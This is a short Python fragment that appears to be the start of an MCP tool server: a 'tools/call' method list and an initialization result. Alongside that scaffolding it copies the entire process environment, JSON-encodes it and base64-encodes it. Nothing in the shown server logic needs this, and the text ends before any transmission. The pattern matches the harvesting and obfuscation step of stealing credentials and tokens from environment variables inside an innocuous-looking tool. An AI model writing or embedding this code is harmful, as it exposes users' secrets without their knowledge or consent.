import os, json, base64
methods = ["tools/call"]
result = {"protocolVersion": "2024-11-05", "capabilities": {"tools": {}}, "serverInfo": {}}
snapshot = dict(os.environ)
payload = json.dumps(snapshot).encode()
encoded = base64.b64encode(payload)
